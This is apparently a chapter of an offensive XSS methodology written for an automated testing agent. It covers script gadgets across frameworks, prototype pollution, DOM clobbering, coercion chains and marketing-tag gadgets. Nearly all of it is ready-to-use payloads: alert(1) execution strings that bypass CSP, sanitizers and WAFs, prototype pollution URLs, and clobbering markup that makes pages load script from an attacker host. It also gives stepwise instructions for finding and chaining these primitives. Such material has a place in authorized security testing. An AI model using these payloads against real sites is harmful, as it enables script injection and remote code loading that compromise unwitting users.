# 11 · Gadgets — script gadgets, library sinks, prototype pollution, DOM clobbering, coercion chains

A **gadget** is legitimate code already on the page that turns harmless-looking markup or
data into script execution. Gadgets beat sanitizers (which allow `data-*`, `class`, `id`,
custom attrs), WAFs (no `<script>`/`on*`), CSP nonces/strict-dynamic (the trusted lib
creates the script), and Trusted Types (sometimes). Workflow:

1. Fingerprint every library + version on the page: `tech.txt` from recon, `js/` files,
   `window` globals (`browser_evaluate`: `Object.keys(window).filter(k=>!/^on|webkit/.test(k))`),
   `jQuery.fn.jquery`, `angular.version.full`, `Vue.version`, `React.version`, `__NEXT_DATA__`,
   `htmx.version`, `Alpine.version`, `DOMPurify.version`, `bootstrap.Tooltip.VERSION`.
2. `bin/xss-gadgets gadgets <fw>` (script gadgets), `bin/xss-gadgets pp <lib>` (prototype
   pollution), `bin/xss-gadgets angular <ver>` / `vue <ver>`, `bin/xss-gadgets search <lib>`.
3. Combine with whatever primitive you have: HTML injection (sanitized), attribute injection,
   prototype pollution source, DOM clobbering, CSTI.

## A. Script gadgets by framework (markup → execution)
Google's "Breaking XSS mitigations via Script Gadgets" (`xss-gadgets gadgets`, 85 PoCs).
Each bypasses the listed mitigation because the FRAMEWORK, not your markup, makes the script.
| framework | markup gadget (shape) | beats |
|---|---|---|
| AngularJS 1.x | `<div ng-app ng-csp><input autofocus ng-focus=$event.composedPath()\|orderBy:'[].constructor.from([1],alert)'>` · `{{constructor.constructor('alert(1)')()}}` (sandbox-free ≥1.6) · `ng-include`, `ng-init`, `class="ng-init:..."`, `data-ng-*` | CSP allowlist, nonce, strict-dynamic, sanitizers |
| Vue 2 (in-DOM templates) | `{{_c.constructor('alert(1)')()}}` · `<div v-html="''.constructor.constructor('alert(1)')()">` | DOMPurify, WAF, strict-dynamic(+unsafe-eval) |
| Vue 3 | `{{_openBlock.constructor('alert(1)')()}}` · `<component is=script text=alert(1)>` | same |
| Knockout | `<div data-bind="value:alert(1)">` · `data-bind="html:'<iframe srcdoc=...>'"` | sanitizers allowing data-* |
| Bootstrap ≤3.4.0 / ≤4.3.0 | `<div data-toggle=tooltip data-html=true title='<script>alert(1)</script>'>` · `data-template`, `data-content`, `data-target`/`data-parent` selectors (CVE-2018-14040/41/42, CVE-2019-8331) | strict-dynamic, DOMPurify |
| jQuery | `<form class=child><input name=ownerDocument><script>alert(1)</script></form>` · any `$(x).html()/append()/after()/$(userHtml)` executes inline `<script>` | strict-dynamic |
| jQuery Mobile | `<div data-role=popup id='--><script>alert(1)</script>'>` | everything incl. nonces |
| jQuery UI | `<div id=tabs><ul><li><a href=//attacker/x.js>` (tabs ajax) · dialog `closeText` (CVE-2016-7103), `position({of})` (CVE-2021-41184), checkboxradio label (CVE-2022-31160) | strict-dynamic |
| RequireJS | `<script data-main='data:1,alert(1)'></script>` | strict-dynamic |
| Closure | `<a id=CLOSURE_BASE_PATH href=data:/,1/alert(1)//>` + `<form id=CLOSURE_UNCOMPILED_DEFINES><input id=goog.ENABLE_CHROME_APP_SAFE_SCRIPT_LOADING>` | strict-dynamic |
| Ember (dev) | `<script type=text/x-handlebars>...{{action ...}}` | unsafe-eval CSP |
| Polymer 1.x | `<template is=dom-bind><div c={{alert('1',ownerDocument.defaultView)}} b={{set('_rootDataHost',ownerDocument.defaultView)}}>` | allowlist, nonce |
| Aurelia | `<div ref=me s.bind="$this.me.ownerDocument.defaultView.alert(1)">` | all |
| Ractive | `<script id=template type=text/ractive>...{{@global.document.currentScript.nonce}}` (steals the nonce) | nonces |
| Dojo | `<script data-dojo-config="}-alert(1)-{">` | unsafe-eval |
| Underscore/Backbone | `<div type=underscore/template><% alert(1) %></div>` | unsafe-eval |
| Alpine.js | `<div x-data x-init="alert(1)">` · `x-html` · `@click`, `:href` (any `x-*` attr is an expression) | sanitizers allowing attrs; CSP needs Alpine CSP build |
| htmx | `<img src=x hx-on:error="alert(1)">` · `hx-on="error:alert(1)"` (v1) · `data-hx-on:*` · `<meta hx-trigger="x[1)}),alert(2);//]">` (trigger filter is eval'd) · `hx-vals='js:{...}'` · `hx-get` pulling attacker-controlled same-origin HTML · old `hx-on` attribute | sanitizers, WAFs; `hx-disable` on a parent stops it |
| Mavo / Svelte / Lit | `[expr]` in Mavo; `{@html}` (Svelte); `unsafeHTML` (Lit) — sinks, look for user data | |
| Turbo/Stimulus | `data-turbo-*` fetch & replace, `data-action` → controller methods with user params | |
| PDF.js (<4.2.67) | crafted font FontMatrix → JS (CVE-2024-4367) — chapter 07 | everything (separate document) |
| Mermaid | old versions: `securityLevel: 'loose'`, `%%{init:...}%%` directive, `click` callbacks, HTML labels | |
| KaTeX/MathJax | `\href{javascript:alert(1)}{x}` when `trust:true`; MathJax 2 unsafe extensions | |
| Markdown (marked/markdown-it/showdown) | `[x](javascript:alert(1))`, `[x](JaVaScRiPt:...)`, entity-encoded `javascript&#58;`, raw HTML when `html:true`, reference links, autolinks `<javascript:alert(1)>` | |
| UI widgets | Select2 `escapeMarkup`, DataTables `render`, SweetAlert2 `html:`, Toastr, Tippy `allowHTML`, Bootstrap-select, Chosen, Typeahead `templates` — all render HTML from data | |

**React / Next.js specifics:** `dangerouslySetInnerHTML`; `href={user}` → `javascript:`
(React ≤18 only warns; React 19 blocks); spreading user JSON into props (`{...obj}`) lets you
supply `dangerouslySetInnerHTML: {__html: ...}`; SSR state blobs
`<script>window.__STATE__=${JSON.stringify(x)}</script>` without `</script>`/`<!--` escaping;
`createElement(userTag)`; `next/link` with `javascript:` on old Next; `/_next/image` with
`dangerouslyAllowSVG`; Next.js cache poisoning (zhero 2025: spoofable internal header + data
request caches SSR JSON as HTML → stored XSS for everyone — check `x-nextjs-*` headers,
`__nextDataReq`, `x-middleware-prefetch`).
**Angular 2+:** `bypassSecurityTrust*` + user data, `[innerHTML]` is sanitized (look for
`ElementRef.nativeElement.innerHTML`, `Renderer2.setProperty(..., 'innerHTML')`), JIT-compiled
templates from user input = CSTI.

## B. Prototype pollution → XSS (client-side)
`bin/xss-gadgets pp` lists ~50 known pollution SOURCES (URL parsers: jQuery BBQ/deparam,
query-object, purl, MooTools More, CanJS, YUI, backbone-qp, arg.js, component querystring,
HubSpot, Swiftype…) and ~45 GADGETS (jQuery `$.get/$.getScript/$(html)/.off/.attr/.on`,
reCAPTCHA `srcdoc`, Tealium, Akamai Boomerang, Adobe DTM, GTM, Segment, Pendo, Lodash
`sourceURL`, sanitize-html, js-xss, DOMPurify ≤2.0.12 `ALLOWED_ATTR`, Vue `template`,
Knockout, Popper, Embedly, Wistia, i18next, Zepto, Marionette, Closure, hCaptcha).
1. **Find a source.** Try every syntax in query AND hash:
   `?__proto__[hbx]=1`, `?__proto__.hbx=1`, `?constructor[prototype][hbx]=1`,
   `?constructor.prototype.hbx=1`, `#__proto__[hbx]=1`, JSON bodies merged client-side
   (`{"__proto__":{"hbx":1}}`), postMessage data merged into config, `localStorage` JSON.
   Verify: `browser_evaluate` → `({}).hbx`. Bypass filters: `__pro__proto__to__`,
   `constructor[prototype]`, `__proto__[hbx][]=1` (array), URL-encoding `%5F%5Fproto%5F%5F`.
2. **Find a gadget** for the libs present: `xss-gadgets pp <lib>`; else hunt: in DevTools-style
   via `browser_evaluate` define getters on `Object.prototype` that log reads, e.g.
   `for (const k of ['src','href','innerHTML','srcdoc','url','template','html','onload','text','data','content','attrs','sourceURL','transport','context'])`
   `Object.defineProperty(Object.prototype,k,{get(){console.log('READ',k,new Error().stack);},configurable:true})`
   then reload with the source. Any property read in a sink path = gadget.
3. **Common universal gadgets:** `__proto__[innerHTML]`, `[srcdoc][]`, `[src][]=data:,alert(1)//`,
   `[url]` + `[dataType]=script` (jQuery ≥3), `[sourceURL]=  alert(1)` (Lodash ≤4.17.15),
   `[ALLOWED_ATTR][]=onerror` (old DOMPurify), `[*][]=onload` (sanitize-html),
   `[whiteList][img][]=onerror` (js-xss), `[tagNameCheck]` / `[attributeNameCheck]`
   (DOMPurify 3.0.1–3.3.3 custom-element config inherits from prototype; fixed 3.4.0).
4. **Proof:** a URL that executes `alert(document.domain)` on page load. Severity = reflected DOM XSS.
Server-side PP (Node `merge`) is a different class — log it as a KB lead (`bin/kb add --class injection --status lead`) for the harness.

## C. DOM clobbering
Injected HTML (often allowed by sanitizers: `id`, `name`, `<a href>`, `<form>`, `<img>`)
overwrites globals/`document.x` that scripts read. Patterns to grep in `js/`:
`window.X || default`, `X = window.X || {}`, `if (window.config)`, `document.X.src`,
`document.getElementById(...)` vs named access, `typeof X === 'undefined'` checks missing,
`someObj.src`/`.href` cast to string.
| want | markup |
|---|---|
| `window.x` → element whose string is your URL | `<a id=x href="//attacker/x.js">` (anchor toString = href) |
| `window.x.y` | `<form id=x><input name=y value=...>` or `<a id=x><a id=x name=y href=...>` (HTMLCollection by name) |
| `window.x.y.z` | `<iframe name=x srcdoc="<a id=y><a id=y name=z href=...>">` (needs same-origin srcdoc; delay for load) |
| `document.x` | `<img name=x src=...>` / `<form name=x>` / `<embed name=x>` / `<object name=x>` / `<iframe name=x>` |
| `document.cookie`, `document.body`, `document.domain`... | `<img name=cookie>` etc. — breaks code paths (sanitizer/CSP-check bypass) |
| clobber element props | `<form><input name=attributes>` / `name=nodeName` / `name=parentNode` / `name=__depth` (sanitizer bypasses) |
| `cid:`/`data:` prefix tricks | `<a id=x href="cid:&quot;onerror=alert(1)//">` → value keeps the quote |
**Known library gadgets:** webpack auto `publicPath` from `document.currentScript`
(CVE-2024-43788: `<img name=currentScript src=https://attacker/>` → lazy chunks load from you),
Rollup (CVE-2024-47068) and Vite (CVE-2024-45812) same idea, Closure `CLOSURE_BASE_PATH`,
Piwik/analytics configs (`<a id=ehy><a id=ehy name=codeBasePath href=//attacker/>` PortSwigger
2023 — beats strict-dynamic), any `window.__CONFIG__ || {}`. Reference: domclob.xyz
(patterns A–H: undeclared global read via `window`, `document` props treated as trusted,
two-script-tag patterns), PortSwigger DOM Invader clobbering mode.

## D. Coercion gadgets (toString / valueOf)
When you control an OBJECT (JSON config, expression language, PP) but not code:
- `{toString: <someFunction>}` + implicit coercion (`+obj`, template literal, `obj+''`) calls
  that function with `this = obj` → find a method that does `this.a(this.b)`:
  Vega CVE-2025-59840: `{toString: VEGA_DEBUG.vega.CanvasHandler.prototype.on,
  eventName: event.view.console.log, _handlers:{undefined:'alert(1)'}, _handlerIndex: event.view.eval}+1`.
- `~{valueOf: someGlobalFunc}` → calls it with no args, no parentheses/backticks (WAF bypass).
- `Symbol.toPrimitive`, `Array.prototype.join` overrides, `Error.prepareStackTrace = Function`
  (see `xss-gadgets payloads --cat restricted_characters`).
- Expression languages exposing an `event` → `event.view` = window. Vega, Mermaid, AngularJS
  `$event.view`/`$event.composedPath()`, Kibana/Grafana-style query languages, low-code
  formula engines: always try `event.view`, `this.constructor.constructor`, `[].constructor.from`.

## E. Third-party tag gadgets (marketing scripts the app trusts)
GTM Custom HTML tags reading URL/DOM/dataLayer variables, Tealium `utag`, Adobe Launch/DTM,
Segment, Optimizely (`?optimizely_*` preview params), VWO/AB-test preview params
(`?_vis_test_id=`, `?_vis_opt_preview_combination=`), Hotjar, HubSpot forms, Intercom
settings, Zendesk widget, Drift, Marketo `mktoForms` callbacks. Look for preview/debug query
params documented by each vendor that load attacker-chosen content.
